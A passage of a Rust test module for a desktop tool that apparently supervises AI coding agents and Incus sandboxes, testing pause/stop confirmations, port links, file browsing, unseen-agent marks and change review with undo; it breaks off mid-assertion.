            "44 °C, 73 of 250 W, fan at 52%",
            "73 of 250 W, fan at 52%",
            "88 °C, too hot, slowed down to protect itself",
        ] {
            assert!(shows(&app, words), "the view does not show {words:?}");
        }
        // Under the dials, in fewer words.
        let mut panel = App::new(None, Mode::LightGrey);
        let _ = panel.update(Message::Watch(Update::Sight(Sight {
            meters: vec![
                Meter::new(Gauge::Ram, "RAM", 11_878, 30_983),
                Meter {
                    health: Some(health(44, false)),
                    ..Meter::new(Gauge::Card(0), "RTX 2080 Ti", 3_092, 11_264)
                },
                Meter {
                    health: Some(health(88, false)),
                    ..Meter::new(Gauge::Card(1), "RTX 2080 Ti", 882, 11_264)
                },
            ],
            ..Sight::default()
        })));
        let _ = panel.update(Message::Tab(wall::Tab::Pc));
        assert!(shows(&panel, "44 °C, 73 W"));
        // Under a dial as narrow as the simulator's window leaves, the warning in its fewest words.
        assert!(shows(&panel, "88 °C"));
    }
}

#[cfg(test)]
mod resting_tests {
    use super::tests::{clicks, drawn, feed, outputs, shows, shows_in};
    use super::*;
    use crate::model::{Limits, Source, Uses};

    /// A sandbox of Heron's as the wall shows it, running or not: `now` is what Incus says it
    /// is doing, "running", "frozen" or "stopped".
    fn sandbox(now: &str) -> Item {
        Item {
            id: "incus:ai-sandbox/debian-13-abc123".to_owned(),
            source: Source::Incus,
            kind: Kind::Machine,
            isolation: Isolation::Container,
            name: "debian-13-abc123".to_owned(),
            running: now == "running",
            started_by: "MCP: Test the sandbox tools".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: now.to_owned(),
            active: false,
            since: None,
            detail: Detail::Incus {
                project: "ai-sandbox".to_owned(),
                template: Some("debian-13".to_owned()),
                task: None,
                expires_at: None,
                snapshots: Vec::new(),
                limits: Limits::default(),
                asks: Vec::new(),
            },
            ending: Some(Ending::Sandbox {
                name: "debian-13-abc123".to_owned(),
            }),
        }
    }

    /// A window with `item` on its wall and its view open, which has read what Heron knows of
    /// the sandbox: why it rests, whether it runs Windows, its address and its ports.
    fn viewing(item: Item, facts: view::Sandbox) -> App {
        let mut app = App::new(Some(Open::Thing(item.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![item],
            ..Sight::default()
        })));
        let want = Want::Sandbox {
            name: "debian-13-abc123".to_owned(),
        };
        let _ = app.update(Message::View((want, Seen::Sandbox(facts))));
        app
    }

    fn linux(ports: Vec<u16>) -> view::Sandbox {
        view::Sandbox {
            rest: None,
            windows: false,
            address: Some("10.43.83.239".to_owned()),
            ports: Ok(ports),
        }
    }

    static POWERED: std::sync::Mutex<Vec<change::Power>> = std::sync::Mutex::new(Vec::new());

    fn powered(sandbox: &str, power: change::Power) -> anyhow::Result<String> {
        assert_eq!(sandbox, "debian-13-abc123");
        POWERED
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .push(power);
        Ok(format!("Done: {power:?}."))
    }

    /// A running sandbox is paused at once; stopping it asks first, and "No" does nothing. A
    /// paused one is resumed or stopped, a stopped one started; each view says why it rests.
    #[test]
    fn a_sandbox_pauses_at_once_and_stops_only_after_a_yes() {
        let mut app = viewing(sandbox("running"), linux(Vec::new()));
        app.powerer = powered;
        let pause = clicks(&app, "Pause");
        assert!(matches!(&pause[..], [Message::Power(change::Power::Pause)]));
        let pausing = app.update(Message::Power(change::Power::Pause));
        assert!(shows(&app, "Pausing…"));
        // A second click while it is being paused does nothing more.
        assert!(outputs(app.update(Message::Power(change::Power::Pause))).is_empty());
        feed(&mut app, outputs(pausing));
        assert!(shows(&app, "Done: Pause."));

        let stop = clicks(&app, "Stop");
        assert!(matches!(&stop[..], [Message::Power(change::Power::Stop)]));
        assert_eq!(app.update(Message::Power(change::Power::Stop)).units(), 0);
        let question = "Stop this sandbox? What runs in it is stopped; its files stay, and its time limit runs on. \
                        It stays stopped until you start it again, and an agent that calls it is told that you \
                        stopped it.";
        assert!(shows(&app, question));
        let no = clicks(&app, "No");
        assert!(matches!(&no[..], [Message::KeepIt]));
        feed(&mut app, no);
        assert!(!shows(&app, question));
        let _ = app.update(Message::Power(change::Power::Stop));
        let yes = clicks(&app, "Yes, stop it");
        assert!(matches!(&yes[..], [Message::StopNow]));
        let stopping = app.update(Message::StopNow);
        assert!(shows(&app, "Stopping…"));
        feed(&mut app, outputs(stopping));
        assert!(shows(&app, "Done: Stop."));
        let done = POWERED
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .clone();
        assert_eq!(done, [change::Power::Pause, change::Power::Stop]);

        // Paused: it says what that keeps, and offers Resume and Stop, no shell.
        let paused = viewing(sandbox("frozen"), linux(Vec::new()));
        assert!(shows(
            &paused,
            "Paused: nothing in it runs, and it still holds all its memory. An agent's next call resumes it."
        ));
        assert!(shows(&paused, "Resume") && shows(&paused, "Stop") && !shows(&paused, "Open a shell"));
        let resume = clicks(&paused, "Resume");
        assert!(matches!(&resume[..], [Message::Power(change::Power::Resume)]));
        // Its time limit runs on while it rests, and its card says so.
        let mut timed = sandbox("frozen");
        if let Detail::Incus { expires_at, .. } = &mut timed.detail {
            *expires_at = Some(heron_core::incus::now() + 25 * 60);
        }
        assert!(shows(
            &viewing(timed, linux(Vec::new())),
            "sandbox, paused, 25 min left"
        ));

        // Stopped by the timer, or by you: it says which, and offers Start.
        let idle = view::Sandbox {
            rest: Some(Rest::Idle(30)),
            ..linux(Vec::new())
        };
        let stopped = viewing(sandbox("stopped"), idle);
        assert!(shows(
            &stopped,
            "Stopped after 30 idle minutes, to give its memory back to this PC. Its files are kept; an agent's \
             next call starts it again."
        ));
        let start = clicks(&stopped, "Start");
        assert!(matches!(&start[..], [Message::Power(change::Power::Start)]));
        assert!(!shows(&stopped, "Pause") && !shows(&stopped, "Stop"));
        let by_you = view::Sandbox {
            rest: Some(Rest::ByYou),
            ..linux(Vec::new())
        };
        assert!(shows(
            &viewing(sandbox("stopped"), by_you),
            "Stopped by you. Its files are kept. An agent that calls it is told you stopped it; it stays \
             stopped until you start it."
        ));
    }

    /// A running Linux sandbox's ports are links that open its address in the browser; a
    /// Windows one says links are for Linux; with nothing listening there is no Ports part.
    #[test]
    fn a_running_sandbox_offers_a_link_to_each_port_it_listens_on() {
        let app = viewing(sandbox("running"), linux(vec![3000, 8080]));
        assert!(shows(&app, "http://10.43.83.239:8080"));
        let open = clicks(&app, "Open port 3000");
        assert!(matches!(&open[..], [Message::Visit(url)] if url == "http://10.43.83.239:3000"));
        assert!(!shows(&viewing(sandbox("running"), linux(Vec::new())), "Ports"));
        let windows = view::Sandbox {
            windows: true,
            ports: Ok(Vec::new()),
            ..linux(Vec::new())
        };
        assert!(shows(
            &viewing(sandbox("running"), windows),
            "Links to its ports are made for Linux sandboxes only."
        ));
        // A paused one serves nothing.
        assert!(!shows(&viewing(sandbox("frozen"), linux(vec![3000])), "Open port 3000"));
    }

    static COPIED: std::sync::Mutex<Vec<(String, String)>> = std::sync::Mutex::new(Vec::new());

    fn copied(sandbox: &str, path: &str) -> anyhow::Result<String> {
        COPIED
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .push((sandbox.to_owned(), path.to_owned()));
        Ok("Copied to ~/Downloads/heron/debian-13-abc123/notes.txt.".to_owned())
    }

    fn entry(name: &str, folder: bool, bytes: Option<u64>) -> view::Entry {
        view::Entry {
            name: name.to_owned(),
            folder,
            bytes,
            changed: Some(1_795_480_000),
        }
    }

    /// The Files part starts in /root, walks into a folder and up again, opens a file read
    /// only, and copies it into Downloads. It reads the folder and the file only while they show.
    #[test]
    fn a_sandbox_s_files_are_walked_read_and_copied_to_downloads() {
        let mut app = viewing(sandbox("running"), linux(Vec::new()));
        app.copier = copied;
        let root = Want::Folder {
            name: "debian-13-abc123".to_owned(),
            path: "/root".to_owned(),
            windows: false,
        };
        assert_eq!(app.file_wants(), std::slice::from_ref(&root));
        let listed = Seen::Folder(vec![entry("src", true, None), entry("notes.txt", false, Some(4300))]);
        let _ = app.update(Message::View((root, listed)));
        // Looked at twelve minutes after both changed.
        app.now = UNIX_EPOCH + Duration::from_secs(1_795_480_000 + 12 * 60);
        assert!(shows(&app, "/root") && shows(&app, "12 min ago") && shows(&app, "4.2 KB, 12 min ago"));
        let into = clicks(&app, "src/");
        assert!(matches!(&into[..], [Message::Browse(path)] if path == "/root/src"));
        let up = clicks(&app, "Up");
        assert!(matches!(&up[..], [Message::Browse(path)] if path == "/"));

        let open = clicks(&app, "notes.txt");
        assert!(matches!(&open[..], [Message::Read(Some(path))] if path == "/root/notes.txt"));
        feed(&mut app, open);
        let file = Want::File {
            name: "debian-13-abc123".to_owned(),
            path: "/root/notes.txt".to_owned(),
        };
        assert_eq!(app.file_wants().last(), Some(&file));
        let read = Seen::File {
            text: Some("hello from the sandbox".to_owned()),
            more: true,
        };
        let _ = app.update(Message::View((file.clone(), read)));
        assert!(shows(&app, "hello from the sandbox"));
        assert!(shows(
            &app,
            "Only its first 64 KB show here. Copy it to Downloads for all of it."
        ));
        let copy = app.update(Message::CopyOut("/root/notes.txt".to_owned()));
        assert!(shows(&app, "Copying…"));
        feed(&mut app, outputs(copy));
        assert!(shows(&app, "Copied to ~/Downloads/heron/debian-13-abc123/notes.txt."));
        let done = COPIED.lock().unwrap_or_else(std::sync::PoisonError::into_inner).clone();
        assert_eq!(done, [("debian-13-abc123".to_owned(), "/root/notes.txt".to_owned())]);
        let _ = app.update(Message::View((
            file,
            Seen::File {
                text: None,
                more: false,
            },
        )));
        assert!(shows(&app, "It is not text. Copy it to Downloads to open it."));

        // Walking on closes the file and reads the new folder instead.
        feed(&mut app, vec![Message::Browse("/root/src".to_owned())]);
        assert_eq!(
            app.file_wants(),
            [Want::Folder {
                name: "debian-13-abc123".to_owned(),
                path: "/root/src".to_owned(),
                windows: false,
            }]
        );
        assert!(shows(&app, "Reading…"));
        // Stopped, it reads nothing and says when its files show.
        let stopped = viewing(sandbox("stopped"), linux(Vec::new()));
        assert!(stopped.file_wants().is_empty());
        assert!(shows(&stopped, "Its files show here while it runs."));
    }

    /// Paths of a sandbox are walked the way its system writes them.
    #[test]
    fn a_path_goes_up_and_in_the_way_its_system_writes_it() {
        assert_eq!(inside("/root", "a b"), "/root/a b");
        assert_eq!(inside("/", "etc"), "/etc");
        assert_eq!(inside(r"C:\", "Users"), r"C:\Users");
        assert_eq!(inside(r"C:\Users", "it's"), r"C:\Users\it's");
        assert_eq!(above("/root/src").as_deref(), Some("/root"));
        assert_eq!(above("/root").as_deref(), Some("/"));
        assert_eq!(above("/"), None);
        assert_eq!(above(r"C:\Users\x").as_deref(), Some(r"C:\Users"));
        assert_eq!(above(r"C:\Users").as_deref(), Some(r"C:\"));
        assert_eq!(above(r"C:\"), None);
        assert_eq!(size(607), "607 B");
        assert_eq!(size(4300), "4.2 KB");
        assert_eq!(size(3 << 30), "3.0 GB");
    }

    /// An agent that finishes or asks while you are not looking gets a "new" plate until you open
    /// its view; `n` on the wall (or `Alt+N` anywhere) opens the next agent needing you, questions
    /// first; and a hot or nearly full card still warns when a longer span hides the dials.
    #[test]
    fn unseen_mark_next_key_and_warnings_at_every_span() {
        let mut app = App::new(None, Mode::LightGrey);
        let busy = |id: &str, name: &str| Item {
            id: id.to_owned(),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: name.to_owned(),
            running: true,
            started_by: "Tern, tab 1".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "working".to_owned(),
            active: true,
            since: Some(100),
            detail: Detail::Agent {
                state_file: None,
                harness: "omp".to_owned(),
                pid: 1,
                folder: None,
                pane: Some(1),
                session_file: None,
                last_deed: None,
                helpers: Vec::new(),
                asks: Vec::new(),
                worker: None,
            },
            ending: None,
        };
        // First look: two busy agents, cool card.
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![busy("a1", "Alpha"), busy("a2", "Beta")],
            meters: vec![Meter::new(Gauge::Card(0), "RTX 2080 Ti", 2000, 11_264)],
            ..Sight::default()
        })));
        assert!(app.unseen.is_empty());
        // Alpha stops working (waits), Beta asks a question, card 0 fills to 96%.
        let mut alpha = busy("a1", "Alpha");
        alpha.active = false;
        let mut beta = busy("a2", "Beta");
        beta.active = false;
        if let Detail::Agent { asks, .. } = &mut beta.detail {
            asks.push(Ask {
                id: None,
                at: heron_core::incus::now() + 10,
                prompt: Prompt::Confirm {
                    title: "Ship it?".to_owned(),
                    message: String::new(),
                },
            });
        }
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![alpha, beta],
            meters: vec![Meter::new(Gauge::Card(0), "RTX 2080 Ti", 10_850, 11_264)],
            ..Sight::default()
        })));
        assert!(app.unseen.contains("a1") && app.unseen.contains("a2"));
        assert!(shows(&app, "new"));
        // The card's warning: on the readout whichever tab is open, and in full on "This PC".
        assert!(shows(&app, "1 warns"));
        let _ = app.update(Message::Tab(wall::Tab::Pc));
        assert!(shows(&app, "96% full"));
        // On a 24 h span where dials are hidden, the card warning still shows.
        let _ = app.update(Message::Span(Span::Day));
        assert!(shows(&app, "Card 0: 96% full"));
        // `n` on the wall opens Beta first (questions before waiting) and clears Beta's unseen mark.
        let _ = app.update(Message::NextNeedsYou { bare: true });
        assert_eq!(app.open, Some(Open::Thing("a2".to_owned())));
        assert_eq!(app.tab, wall::Tab::Agents, "the wall shows the tab of what was opened");
        assert!(!app.unseen.contains("a2") && app.unseen.contains("a1"));
        // While a view is open, bare `n` is ignored (so typing works), while `Alt+N` moves on to Alpha.
        let _ = app.update(Message::NextNeedsYou { bare: true });
        assert_eq!(app.open, Some(Open::Thing("a2".to_owned())));
        let _ = app.update(Message::NextNeedsYou { bare: false });
        assert_eq!(app.open, Some(Open::Thing("a1".to_owned())));
        assert!(app.unseen.is_empty());
    }

    /// Task view offers "Its own copy" (on by default) for a git folder; the agent view shows
    /// changed files and ask-first copy finish buttons; Changes page opens, attaches a line
    /// comment and sends it through the stand-in keeper, and asks before Undo.
    #[test]
    fn review_work_copy_switch_changes_comments_undo_and_finish_asks() {
        use std::sync::Mutex;
        static STARTED_COPY: Mutex<Vec<bool>> = Mutex::new(Vec::new());
        fn fake_start(
            _: &str,
            _: &str,
            _: Harness,
            _: Option<&str>,
            own_copy: bool,
        ) -> anyhow::Result<(String, Option<String>)> {
            STARTED_COPY.lock().unwrap().push(own_copy);
            Ok(("aa11bb22".to_owned(), None))
        }
        static ORDERS: Mutex<Vec<String>> = Mutex::new(Vec::new());
        fn fake_keeper(_: &str, order: &Order) -> anyhow::Result<()> {
            if let Order::Say { text } = order {
                ORDERS.lock().unwrap().push(text.clone());
            }
            Ok(())
        }
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        app.starter = fake_start;
        app.keeper = fake_keeper;
        let _ = app.update(Message::Folder("~/Projects/heron".to_owned()));
        let _ = app.update(Message::GitFacts(
            "~/Projects/heron".to_owned(),
            Some(copy::GitFacts {
                repo: PathBuf::from("/tmp/heron"),
                sub: PathBuf::new(),
                head: Some("58fe529abc".to_owned()),
                branch: Some("main".to_owned()),
                dirty_files: 2,
                will_copy: vec![".env".to_owned(), "target".to_owned()],
            }),
        ));
        assert!(shows(&app, "Its own copy"));
        let _ = app.update(Message::Task(text_editor::Action::Edit(text_editor::Edit::Insert('x'))));
        let started = app.update(Message::Start);
        feed(&mut app, outputs(started));
        assert_eq!(*STARTED_COPY.lock().unwrap(), [true]);

        // Agent view with Changed + Copy loaded shows files, "See the changes", and "When it is done".
        let agent = Item {
            id: "worker:ab12".to_owned(),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: "Fix it".to_owned(),
            running: true,
            started_by: "Heron".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "waiting for you".to_owned(),
            active: false,
            since: Some(100),
            detail: Detail::Agent {
                state_file: None,
                harness: "omp".to_owned(),
                pid: 42,
                folder: Some("/tmp/copy-1".to_owned()),
                pane: None,
                session_file: None,
                last_deed: None,
                helpers: Vec::new(),
                asks: Vec::new(),
                worker: Some(crate::model::Worker {
                    id: "ab12".to_owned(),
                    model: None,
                    task: "Fix it".to_owned(),
                    said: None,
                    ended: None,
                }),
            },
            ending: None,
        };
        let mut app = App::new(Some(Open::Thing(agent.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        app.keeper = fake_keeper;
        let fake_copy = copy::Copy {
            id: "ab12".to_owned(),
            repo: PathBuf::from("/tmp/heron"),
            sub: PathBuf::new(),
            path: PathBuf::from("/tmp/copy-1"),
            branch: "heron/fix-ab12".to_owned(),
            base: "58fe529".to_owned(),
            base_branch: Some("main".to_owned()),
            made_at: 1000,
            copied: Vec::new(),
            finished: None,
            hooks: None,
        };
        let since = changes::Since::Start {
            folder: PathBuf::from("/tmp/copy-1"),
            commit: "58fe529".to_owned(),
        };
        let file = changes::FileSum {
            path: "src/app.rs".to_owned(),
            old_path: None,
            status: changes::Status::Changed,
            added: Some(1),
            removed: Some(1),
            its_own: true,
        };
        let changed_want = Want::Changed {
            worker_id: Some("ab12".to_owned()),
            folder: "/tmp/copy-1".to_owned(),
            session_file: None,
        };
        let _ = app.update(Message::View((
            changed_want.clone(),
            Seen::Changed(Box::new(view::Changed {
                since: since.clone(),
                copy: Some(fake_copy),
                summary: changes::Summary {
                    files: vec![file.clone()],
                    ..changes::Summary::default()
                },
                problem: None,
            })),
        )));
        assert!(shows(&app, "See the changes"));
        assert!(shows(&app, "Bring it into heron"));
        // Clicking "Bring it into heron" asks first; "No" clears it.
        let bring = clicks(&app, "Bring it into heron");
        feed(&mut app, bring);
        assert!(shows(&app, "Yes, bring it in"));
        feed(&mut app, vec![Message::KeepIt]);
        assert!(!shows(&app, "Yes, bring it in"));

        // Open the Changes page, load a diff, add a line comment, send it, and check Undo asks first.
        let _ = app.update(Message::Open(Open::Changes(agent.id.clone())));
        let _ = app.update(Message::View((
            changed_want,
            Seen::Changed(Box::new(view::Changed {
                since: since.clone(),
                copy: None,
                summary: changes::Summary {
                    files: vec![file.clone()],
                    ..changes::Summary::default()
                },
                problem: None,
            })),
        )));
        let diff_want = Want::Diff {
            since,
            path: "src/app.rs".to_owned(),
            old_path: None,
            limit: changes::DEFAULT_CAP,
        };
        let _ = app.update(Message::View((
            diff_want,
            Seen::Diff(changes::parse_unified(
                "@@ -1,1 +1,1 @@\n-old line\n+new line\n",
                "src/app.rs",
                changes::DEFAULT_CAP,
            )),
        )));
        assert!(shows(&app, "app.rs"));
        let _ = app.update(Message::Changes(changes_view::Act::PickFile("src/app.rs".to_owned())));
        assert!(shows(&app, "Undo this file"));
        let _ = app.update(Message::Changes(changes_view::Act::AskUndo(file)));
        assert!(shows(&app, "Yes, undo it"));
        let _ = app.update(Message::Changes(changes_view::Act::CancelUndo));
        assert!(!shows(&app, "Yes, undo it"));

        let _ = app.update(Message::Changes(changes_view::Act::StartComment {
            path: "src/app.rs".to_owned(),
            line: 1,
            removed: false,
            quote: "new line".to_owned(),
        }));
        let _ = app.update(Message::Changes(changes_view::Act::CommentText(
            "Keep old line".to_owned(),
        )));
        let _ = app.update(Message::Changes(changes_view::Act::AddComment));
        assert!(shows(&app, "Send 1 comment"));
        let sent = app.update(Message::Changes(changes_view::Act::SendComments));
        feed(&mut app, outputs(sent));
        let orders = ORDERS.lock().unwrap();
        assert!(orders.iter().any(|o| o.contains("Keep old line")), "{orders:?}");
    }

    /// An agent Heron started, waiting, working in `folder`.
    fn heron_agent(id: &str, folder: &str) -> Item {
        Item {
            id: format!("worker:{id}"),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: format!("Agent {id}"),
            running: true,
            started_by: "Heron".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "waiting for you".to_owned(),
            active: false,
            since: Some(100),
            detail: Detail::Agent {
                state_file: None,
                harness: "omp".to_owned(),
                pid: 42,
                folder: Some(folder.to_owned()),
                pane: None,
                session_file: None,
                last_deed: None,
                helpers: Vec::new(),
                asks: Vec::new(),
                worker: Some(crate::model::Worker {
                    id: id.to_owned(),
                    model: None,
                    task: "Fix it".to_owned(),
                    said: None,
                    ended: None,
                }),
            },
            ending: None,
        }
    }

    /// A file changed by an agent.
    fn changed_file(path: &str) -> changes::FileSum {
        changes::FileSum {
            path: path.to_owned(),
            old_path: None,
            status: changes::Status::Changed,
            added: Some(1),
            removed: Some(1),
            its_own: true,
        }
    }

    /// A copy of `/tmp/heron` for the agent `id`, started at commit `base`.
    fn work_copy(id: &str, base: &str) -> copy::Copy {
        copy::Copy {
            id: id.to_owned(),
            repo: PathBuf::from("/tmp/heron"),
            sub: PathBuf::new(),
            path: PathBuf::from(format!("/tmp/copy-{id}")),
            branch: format!("heron/fix-{id}"),
            base: base.to_owned(),
            base_branch: Some("main".to_owned()),
            made_at: 1000,
            copied: Vec::new(),
            finished: None,
            hooks: None,
        }
    }

    /// `app` reads what the agent `item` changed: `files`, since `since`, in `copy` if any.
    fn reads_changes(app: &mut App, item: &Item, since: changes::Since, copy: Option<copy::Copy>, files: &[&str]) {
        let Detail::Agent { folder, worker, .. } = &item.detail else {
            panic!("not an agent");
        };
        let want = Want::Changed {
            worker_id: worker.as_ref().map(|worker| worker.id.clone()),
            folder: folder.clone().unwrap_or_default(),
            session_file: None,
        };
        let summary = changes::Summary {
            files: files.iter().map(|path| changed_file(path)).collect(),
            ..changes::Summary::default()
        };
        let changed = view::Changed {
            since,
            copy,
            summary,
            problem: None,
        };
        let _ = app.update(Message::View((want, Seen::Changed(Box::new(changed)))));
    }

    /// Undo says what it really puts back: "before it started" only from a start that was
    /// marked; else "at the last commit", saying the user's own edits go too. The note sent to
    /// the agent says the same.
    #[test]
    fn undo_asks_in_words_of_what_it_puts_back() {
        static ORDERS: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());
        fn keeper(_: &str, order: &Order) -> anyhow::Result<()> {
            if let Order::Say { text } = order {
                ORDERS.lock().unwrap().push(text.clone());
            }
            Ok(())
        }
        fn undoer(_: &changes::Since, file: &changes::FileSum) -> anyhow::Result<String> {
            Ok(format!("Put back {}.", file.path))
        }
        let agent = heron_agent("ab12", "/tmp/work");
        let mut app = App::new(Some(Open::Changes(agent.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        (app.keeper, app.undoer) = (keeper, undoer);
        app.changes_page.enter(&agent.id);
        let ask = |app: &mut App| {
            // A window narrower than `WIDE` shows the diff once a file is picked.
            let _ = app.update(Message::Changes(changes_view::Act::PickFile("a.rs".to_owned())));
            let _ = app.update(Message::Changes(changes_view::Act::AskUndo(changed_file("a.rs"))));
        };

        // An agent Heron started whose start could not be marked: only the last commit is known.
        let last = changes::Since::LastCommit {
            folder: PathBuf::from("/tmp/work"),
        };
        reads_changes(&mut app, &agent, last, None, &["a.rs"]);
        ask(&mut app);
        assert!(shows(
            &app,
            "Put back a.rs as it was at the last commit? Every change made to it since is lost: the agent's, and your own uncommitted edits to it too."
        ));
        assert!(!shows(
            &app,
            "Put back a.rs as it was before it started? What it changed in this file is lost."
        ));
        let undone = app.update(Message::Changes(changes_view::Act::ConfirmUndo));
        feed(&mut app, outputs(undone));
        let sent = app.update(Message::Changes(changes_view::Act::SendComments));
        feed(&mut app, outputs(sent));
        let orders = ORDERS.lock().unwrap().clone();
        assert!(
            orders
                .iter()
                .any(|o| o.contains("I put back a.rs as it was at the last commit.")),
            "{orders:?}"
        );

        // Its start was marked: before it started.
        let start = changes::Since::Start {
            folder: PathBuf::from("/tmp/work"),
            commit: "abc1234".to_owned(),
        };
        reads_changes(&mut app, &agent, start, None, &["a.rs"]);
        ask(&mut app);
        assert!(shows(
            &app,
            "Put back a.rs as it was before it started? What it changed in this file is lost."
        ));
    }

    /// In an agent's copy, Undo deletes nothing that was copied in from the user's folder
    /// before the agent started, which shows as new once the agent stops ignoring it; nor does
    /// the note to the agent say that it was put back.
    #[test]
    fn undo_in_a_copy_keeps_what_was_copied_in() {
        fn undoer(_: &changes::Since, file: &changes::FileSum) -> anyhow::Result<String> {
            Ok(format!("Put back {}.", file.path))
        }
        let agent = heron_agent("ab12", "/tmp/copy-ab12");
        let mut app = App::new(Some(Open::Changes(agent.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        app.undoer = undoer;
        app.changes_page.enter(&agent.id);
        let mut copy = work_copy("ab12", "abc1234");
        copy.copied = vec![".env".to_owned(), "target".to_owned()];
        let start = changes::Since::Start {
            folder: copy.path.clone(),
            commit: copy.base.clone(),
        };
        let files = [".env", "target/debug/app", "targets.rs", ".env.example"];
        reads_changes(&mut app, &agent, start, Some(copy), &files);
        let mut undo = |path: &str, status| {
            let file = changes::FileSum {
                status,
                ..changed_file(path)
            };
            let _ = app.update(Message::Changes(changes_view::Act::AskUndo(file)));
            let undone = app.update(Message::Changes(changes_view::Act::ConfirmUndo));
            feed(&mut app, outputs(undone));
            let put_back = app.changes_page.undone.iter().any(|put| put.path == path);
            (app.changes_page.note.clone().unwrap_or_default(), put_back)
        };
        let (note, put_back) = undo(".env", changes::Status::Added);
        assert!(note.contains(".env was copied in from your folder"), "{note}");
        assert!(!put_back);
        let (note, put_back) = undo("target/debug/app", changes::Status::Added);
        assert!(note.contains("is in target, which was copied in"), "{note}");
        assert!(!put_back);
        // What the agent made is still undone, and so is what it changed.
        for path in ["targets.rs", ".env.example"] {
            assert_eq!(undo(path, changes::Status::Added), (format!("Put back {path}."), true));
        }
        assert!(undo("target/debug/app", changes::Status::Changed).1);
    }

    /// "Show in Tern" only says how it went: comments not yet copied stay.
    #[test]
    fn show_in_tern_keeps_unsent_comments() {
        let mut app = App::new(None, Mode::LightGrey);
        app.changes_page.enter("process:7");
        app.changes_page.general = "Use smaller steps".to_owned();
        let _ = app.update(Message::Changes(changes_view::Act::Shown(
            "process:7".to_owned(),
            Ok(String::new()),
        )));
        assert_eq!(app.changes_page.general, "Use smaller steps");
        assert_eq!(app.changes_page.note.as_deref(), Some("Shown in Tern."));
    }

    /// The Changes page of an agent keeps what was typed, what was put back and the file shown
    /// when it is closed and opened again, and the file shown when the list is read again in
    /// another order; another agent's page starts empty.
    #[test]
    fn the_changes_page_keeps_its_work_and_the_file_shown() {
        let (agent, other) = (heron_agent("ab12", "/tmp/work"), heron_agent("cd34", "/tmp/else"));
        let mut app = App::new(Some(Open::Thing(agent.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone(), other.clone()],
            ..Sight::default()
        })));
        let start = || changes::Since::Start {
            folder: PathBuf::from("/tmp/work"),
            commit: "abc1234".to_owned(),
        };
        let _ = app.update(Message::Open(Open::Changes(agent.id.clone())));
        reads_changes(&mut app, &agent, start(), None, &["b.rs", "a.rs"]);
        assert_eq!(app.changes_page.open_file.as_deref(), Some("b.rs"));
        reads_changes(&mut app, &agent, start(), None, &["a.rs", "b.rs"]);
        assert_eq!(
            app.changes_page.open_file.as_deref(),
            Some("b.rs"),
            "the file shown moved"
        );

        let _ = app.update(Message::Changes(changes_view::Act::GeneralText(
            "Smaller steps".to_owned(),
        )));
        let _ = app.update(Message::Changes(changes_view::Act::Undone {
            item: agent.id.clone(),
            path: "a.rs".to_owned(),
            to: changes::Back::Start,
            result: Ok("Put back a.rs.".to_owned()),
        }));
        let _ = app.update(Message::Open(Open::Thing(agent.id.clone())));
        let _ = app.update(Message::Open(Open::Changes(agent.id.clone())));
        assert_eq!(app.changes_page.general, "Smaller steps");
        assert_eq!(app.changes_page.undone.len(), 1);
        assert_eq!(app.changes_page.open_file.as_deref(), Some("b.rs"));

        let _ = app.update(Message::Open(Open::Changes(other.id.clone())));
        assert!(app.changes_page.general.is_empty() && app.changes_page.undone.is_empty());
        assert_eq!(app.changes_page.open_file, None);
    }

    /// How finishing its copy went stays in an agent's view after the agent is gone, which
    /// finishing makes it.
    #[test]
    fn the_end_of_a_copy_shows_after_its_agent_is_gone() {
        let agent = heron_agent("ab12", "/tmp/copy-ab12");
        let mut app = App::new(Some(Open::Thing(agent.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        let words =
            "Its work is on branch heron/fix-ab12 in ~/heron; `git switch heron/fix-ab12` puts it in your folder.";
        let _ = app.update(Message::Finished(
            agent.id.clone(),
            Ok(copy::Outcome::Done(words.to_owned())),
        ));
        let _ = app.update(Message::Watch(Update::Sight(Sight::default())));
        assert!(shows(&app, "It no longer exists."));
        assert!(shows(&app, words));
    }

    /// The copies no agent works in are looked for once the wall has been looked at, not
    /// before; finishing one says how many files it changed, and how it went stays shown once
    /// it has left the list.
    #[test]
    fn orphans_are_listed_after_the_first_look_with_their_real_count() {
        fn sweeper() -> Vec<copy::Orphan> {
            vec![copy::Orphan {
                copy: work_copy("ef56", "abc1234"),
                files: 3,
                tree: None,
            }]
        }
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        app.sweeper = sweeper;
        let first = app.update(Message::Watch(Update::Sight(Sight::default())));
        let swept = outputs(first);
        assert!(
            matches!(&swept[..], [Message::Orphans(orphans)] if orphans.len() == 1),
            "the first look did not sweep"
        );
        let again = app.update(Message::Watch(Update::Sight(Sight::default())));
        assert!(outputs(again).is_empty(), "every look swept");
        feed(&mut app, swept);

        let _ = app.update(Message::Finish {
            item: "orphan:ef56".to_owned(),
            copy: Box::new(work_copy("ef56", "abc1234")),
            how: copy::Finish::ThrowAway,
            task: "heron/fix-ef56".to_owned(),
        });
        assert!(shows(
            &app,
